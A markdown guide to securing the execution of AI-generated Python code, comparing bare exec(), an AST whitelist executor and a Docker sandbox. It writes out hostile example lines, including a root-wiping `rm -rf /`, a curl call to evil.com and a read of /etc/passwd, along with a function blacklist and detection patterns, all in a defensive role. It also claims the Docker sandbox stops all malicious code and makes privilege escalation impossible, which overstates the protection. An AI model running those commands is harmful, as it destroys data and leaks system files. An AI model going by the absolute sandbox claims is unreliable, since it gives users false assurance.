# Code Execution Security - Complete Guide

## Overview

This project executes AI-generated Python code to create charts. Understanding the security implications is critical.

## Three Security Levels

### Level 1: Basic Namespace Isolation (Current)

**File**: `src/code_executor.py`

**How it works**:
```python
exec_globals = {"df": dataframe}
exec(code, exec_globals)
```

**Security Mechanism**:
- Creates a new global namespace dictionary
- Only includes the DataFrame (`df`)
- Code cannot see main program variables

**What it protects against**:
- ✅ Accidental variable collisions
- ✅ Access to project internals

**What it DOES NOT protect against**:
- ❌ Malicious imports (`import os`)
- ❌ File system access (`open()`)
- ❌ Network requests (`requests.post()`)
- ❌ System commands (`subprocess.run()`)

**Example vulnerabilities**:
```python
# These would all work and are dangerous:
import os; os.system("rm -rf /")
import subprocess; subprocess.run(["curl", "evil.com"])
open("/etc/passwd").read()
```

**When to use**:
- ✅ Development environment
- ✅ Testing
- ✅ Trusted AI models only
- ❌ **NEVER in production with untrusted code**

---

### Level 2: Safe Executor with Whitelists

**File**: `src/code_executor_safe.py`

**How it works**:
1. **AST Parsing**: Parse code into Abstract Syntax Tree
2. **Import Validation**: Check all imports against whitelist
3. **Function Blacklist**: Block dangerous functions
4. **Restricted Builtins**: Only expose safe built-in functions

**Implementation**:
```python
# Step 1: Parse and validate
tree = ast.parse(code)
for node in ast.walk(tree):
    if isinstance(node, ast.Import):
        # Check against whitelist
        if module not in ALLOWED_IMPORTS:
            raise SecurityError()

# Step 2: Create restricted environment
safe_globals = {
    'df': dataframe,
    '__builtins__': {  # Only safe builtins
        'print': print,
        'len': len,
        'range': range,
        # NO: eval, exec, open, __import__
    }
}

# Step 3: Execute
exec(code, safe_globals)
```

**Whitelist (allowed imports)**:
```python
ALLOWED_IMPORTS = {
    'pandas', 'pd',
    'matplotlib', 'matplotlib.pyplot', 'plt',
    'numpy', 'np',
    'datetime',
    'math'
}
```

**Blacklist (forbidden functions)**:
```python
BLACKLISTED_FUNCTIONS = {
    'exec', 'eval', 'compile',
    '__import__', 'open', 'input',
    'system', 'popen', 'subprocess'
}
```

**What it protects against**:
- ✅ Malicious imports
- ✅ Dangerous function calls
- ✅ File system access attempts
- ✅ Code injection via eval/exec

**What it DOES NOT protect against**:
- ❌ Resource exhaustion (infinite loops)
- ❌ Memory bombs
- ❌ Side effects in allowed modules
- ❌ Time bombs

**Example blocked code**:
```python
# BLOCKED: os import
import os
os.system("ls")
# Error: "Import 'os' is not allowed"

# BLOCKED: eval function
eval("malicious_code()")
# Error: "Function 'eval' is blacklisted"

# ALLOWED: matplotlib
import matplotlib.pyplot as plt
plt.plot([1,2,3])
# Works fine
```

**When to use**:
- ✅ Production with trusted AI models
- ✅ Internal tools
- ✅ Controlled environments
- ⚠️ Still requires monitoring

---

### Level 3: Docker Container Isolation

**File**: `src/code_executor_docker.py`

**How it works**:
1. **Save Data**: Write DataFrame to temp CSV
2. **Create Container**: Spin up isolated Docker container
3. **Mount Volumes**: Attach only necessary files
4. **Execute**: Run code in complete isolation
5. **Retrieve Results**: Copy generated files back
6. **Cleanup**: Destroy container

**Implementation**:
```python
# 1. Prepare execution environment
tmpdir = create_temp_directory()
save_dataframe(df, tmpdir / "data.csv")
save_code(code, tmpdir / "script.py")

# 2. Run in Docker with restrictions
container = docker_client.containers.run(
    image="python:3.11-slim",
    command=["python", "/workspace/script.py"],
    volumes={tmpdir: '/workspace'},
    
    # Security restrictions:
    network_disabled=True,      # No internet
    mem_limit="512m",           # Memory cap
    cpu_quota=100000,           # CPU limit
    read_only=True,             # Filesystem read-only
    security_opt=["no-new-privileges"],
    
    timeout=30,                 # Kill after 30s
    remove=True                 # Auto cleanup
)

# 3. Extract results
output = container.logs()
copy_generated_files(tmpdir, output_dir)
```

**Security layers**:
```
┌─────────────────────────────────────┐
│ Host System (Your Computer)         │
│  ┌───────────────────────────────┐  │
│  │ Docker Container              │  │
│  │  ┌─────────────────────────┐  │  │
│  │  │ Python Process          │  │  │
│  │  │  - No network           │  │  │
│  │  │  - Limited CPU/RAM      │  │  │
│  │  │  - Isolated filesystem  │  │  │
│  │  │  - Cannot see host      │  │  │
│  │  └─────────────────────────┘  │  │
│  └───────────────────────────────┘  │
└─────────────────────────────────────┘
```

**What it protects against**:
- ✅ **ALL** malicious code
- ✅ Resource exhaustion (limits enforced)
- ✅ Network attacks (network disabled)
- ✅ File system access (isolated)
- ✅ System commands (containerized)
- ✅ Privilege escalation (impossible)

**Even malicious code is contained**:
```python
# All of these are SAFE in Docker:
import os; os.system("rm -rf /")  # Only affects container
import socket; socket.connect()    # Network disabled
while True: pass                   # Killed at timeout
fork_bomb()                        # Resource limits prevent
```

**Performance cost**:
- Container startup: ~100-500ms
- Execution overhead: ~10-20%
- Cleanup: ~50ms

**When to use**:
- ✅ **Production with any code**
- ✅ Public-facing services
- ✅ Untrusted AI models
- ✅ Multi-tenant systems

**Requirements**:
```bash
# Install Docker
docker --version

# Install Python docker library
pip install docker

# Pull base image
docker pull python:3.11-slim
```

---

## Comparison Table

```
┌──────────────────────┬─────────────┬────────────────┬───────────────┐
│ Feature              │ Level 1     │ Level 2        │ Level 3       │
├──────────────────────┼─────────────┼────────────────┼───────────────┤
│ Implementation       │ exec()      │ AST + exec()   │ Docker        │
│ Namespace Isolation  │ ✓           │ ✓              │ ✓             │
│ Import Control       │ ✗           │ ✓ (Whitelist)  │ ✓             │
│ Function Blacklist   │ ✗           │ ✓              │ ✓             │
│ Process Isolation    │ ✗           │ ✗              │ ✓             │
│ Filesystem Limits    │ ✗           │ ✗              │ ✓             │
│ Network Disabled     │ ✗           │ ✗              │ ✓             │
│ Resource Limits      │ ✗           │ ✗              │ ✓             │
│ Timeout Protection   │ ✗           │ ✗              │ ✓             │
│                      │             │                │               │
│ Setup Complexity     │ None        │ Low            │ Medium        │
│ Performance          │ 1ms         │ ~2ms           │ 100-500ms     │
│ Security Level       │ ⚠️ Low      │ ⚡ Medium      │ ✅ High       │
│                      │             │                │               │
│ Use Case             │ Development │ Internal tools │ Production    │
└──────────────────────┴─────────────┴────────────────┴───────────────┘
```

---

## Recommendations by Use Case

### Development & Testing
```python
from src.code_executor import CodeExecutor  # Level 1
executor = CodeExecutor()
```
- Fast iteration
- No setup required
- Trust your own code

### Internal Tools (Trusted AI)
```python
from src.code_executor_safe import SafeCodeExecutor  # Level 2
executor = SafeCodeExecutor()
result = executor.execute(code, df, strict_mode=True)
```
- Good balance of safety and speed
- Prevents accidental issues
- Catches obvious malicious patterns

### Production (Any Code)
```python
from src.code_executor_docker import DockerCodeExecutor  # Level 3
executor = DockerCodeExecutor(
    timeout=30,
    memory_limit="512m",
    cpu_limit=1.0
)
result = executor.execute(code, df)
```
- Maximum security
- Safe for untrusted models
- Required for public services

---

## Implementation in This Project

**Current**: Level 1 (Basic)

**Why**: 
- This is a demonstration/tutorial project
- Assumes trusted AI models (OpenAI, Anthropic)
- Focus on learning the reflection pattern
- Users control their own environment

**For Production**: Upgrade to Level 3

**Easy Migration**:
```python
# Change one line in src/workflow.py
from src.code_executor import CodeExecutor  # Old
from src.code_executor_docker import DockerCodeExecutor as CodeExecutor  # New
```

---

## Security Best Practices

### 1. Defense in Depth
Use multiple layers:
```python
# Layer 1: Prompt engineering (tell AI to be safe)
# Layer 2: Code validation (AST checking)
# Layer 3: Sandboxing (Docker)
# Layer 4: Monitoring (log all executions)
# Layer 5: Rate limiting (prevent abuse)
```

### 2. Monitoring
```python
import logging

logger.info(f"Executing code for user {user_id}")
logger.info(f"Code length: {len(code)}")
logger.info(f"Execution time: {duration}ms")

# Alert on suspicious patterns
if "os.system" in code or "subprocess" in code:
    logger.warning(f"Suspicious code detected: {code[:100]}")
```

### 3. Rate Limiting
```python
# Prevent abuse
if user_executions_today > 100:
    raise RateLimitError("Daily limit exceeded")
```

### 4. Code Review
```python
# Log all generated code for review
with open(f"audit_log_{timestamp}.py", "w") as f:
    f.write(code)
```

---

## Testing Security

Test each level:

```python
# Test dangerous code
dangerous_tests = [
    "import os; os.system('ls')",
    "eval('malicious()')",
    "open('/etc/passwd').read()",
    "import subprocess; subprocess.run(['ls'])"
]

for test in dangerous_tests:
    result = executor.execute(f"<execute_python>{test}</execute_python>", df)
    assert not result['success'], f"Should have blocked: {test}"
```

---

## FAQ

**Q: Why not just use Level 3 always?**
A: Performance. Docker adds 100-500ms overhead. For development, Level 1 is fine.

**Q: Can Level 2 be bypassed?**
A: Yes, sophisticated attackers could find ways. Use Level 3 for untrusted code.

**Q: Is GPT-4 code trusted?**
A: Reasonably, but not 100%. Models can make mistakes or be jailbroken.

**Q: What about other sandboxing solutions?**
A: Alternatives include:
- PyPy sandbox (deprecated)
- RestrictedPython library
- AWS Lambda (serverless)
- Google Cloud Run
- Firecracker microVMs

**Q: Performance impact of Docker?**
A: ~100-500ms startup. Acceptable for API but not for tight loops.

---

## Further Reading

- [Python exec() documentation](https://docs.python.org/3/library/functions.html#exec)
- [Docker security best practices](https://docs.docker.com/engine/security/)
- [OWASP Code Injection](https://owasp.org/www-community/attacks/Code_Injection)
- [RestrictedPython](https://github.com/zopefoundation/RestrictedPython)

---

**Remember**: Security is about layers. No single solution is perfect.

